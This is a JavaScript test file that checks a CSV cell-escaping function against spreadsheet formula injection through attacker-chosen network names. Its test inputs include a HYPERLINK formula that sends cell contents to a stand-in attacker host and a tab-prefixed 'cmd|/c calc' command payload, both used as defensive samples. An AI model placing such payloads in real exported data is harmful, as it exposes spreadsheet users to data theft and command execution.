import assert from 'node:assert/strict'
import { csvCell } from '../../shared/csvCell.js'

// A broadcast name is attacker-chosen, and a spreadsheet runs a leading
// `=`, `+`, `-`, `@`, tab, or carriage return as a formula.
assert.equal(csvCell('=HYPERLINK("http://attacker.tld/"&A1,"open")'), `"'=HYPERLINK(""http://attacker.tld/""&A1,""open"")"`)
assert.equal(csvCell('+1+1'), "'+1+1")
assert.equal(csvCell('-1+1'), "'-1+1")
assert.equal(csvCell('@SUM(A1)'), "'@SUM(A1)")
assert.equal(csvCell('\tcmd|/c calc'), "'\tcmd|/c calc")
assert.equal(csvCell('\rcmd'), `"'\rcmd"`)

// Ordinary names pass through, and the delimiter rules still hold.
assert.equal(csvCell('Home Wi-Fi'), 'Home Wi-Fi')
assert.equal(csvCell('Cafe, Guest'), '"Cafe, Guest"')
assert.equal(csvCell('say "hi"'), '"say ""hi"""')
assert.equal(csvCell('two\nlines'), '"two\nlines"')
assert.equal(csvCell("it's open"), "it's open")

// Numbers stay numbers: a negative reading is not a formula.
assert.equal(csvCell(-58), '-58')
assert.equal(csvCell(0), '0')
assert.equal(csvCell(Number.NaN), '')
assert.equal(csvCell(null), '')
assert.equal(csvCell(undefined), '')

console.log('csv cell checks passed')
